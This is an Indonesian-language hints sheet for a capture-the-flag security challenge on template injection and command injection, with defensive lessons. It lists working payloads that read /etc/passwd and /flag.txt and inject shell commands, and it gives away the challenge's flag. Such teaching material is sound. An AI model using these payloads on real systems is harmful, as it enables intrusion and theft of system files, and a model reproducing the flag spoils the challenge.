# Hints dan Pembelajaran - Template Injection & Other Injections

## Server-Side Template Injection (SSTI)
**Deskripsi**: Eksploitasi template engine untuk eksekusi kode
**Cara Pendekatan**:
- Cari input yang diproses oleh template engine
- Gunakan sintaks template untuk eksekusi ekspresi
- Eksploitasi untuk mendapatkan remote code execution

**Payload Umum**:
```text
${7*7} (akan menghasilkan 49 jika fungsi)
${system('cat /etc/passwd')}
${exec('whoami')}
<%= system('cat /flag.txt') %>
${T(java.lang.Runtime).getRuntime().exec('cat /flag.txt')}
```

**Untuk Challenge UKL**:
- Coba input `${7*7}` di form, jika hasilnya 49 maka SSTI aktif
- Challenge ini menggunakan template engine buatan sendiri
- Ekspresi dalam `${...}` akan dievaluasi sebagai PHP

**Flag Challenge Ini**:
- `UKL2025TKJ{t3mpl4t3_1nj3ct10n_rce}`

**Pembelajaran Keamanan**:
- Jangan pernah mengevaluasi template dari input pengguna
- Gunakan template engine dengan sandboxing
- Validasi dan batasi fungsi yang bisa diakses dalam template

---

## Command Injection
**Deskripsi**: Eksekusi perintah sistem dari input pengguna
**Cara Pendekatan**:
- Cari fungsi yang mengeksekusi perintah sistem (exec, system, shell_exec)
- Masukkan karakter pemisah perintah seperti `;`, `|`, `&`
- Eksploitasi untuk menjalankan perintah arbitrer

**Payload Umum**:
```text
; whoami
| whoami
& whoami
&& whoami
`whoami`
$(whoami)
```

**Pembelajaran Keamanan**:
- Jangan pernah langsung menggabungkan input pengguna ke fungsi eksekusi perintah
- Gunakan input validation dan sanitasi yang ketat
- Batasi perintah yang bisa dijalankan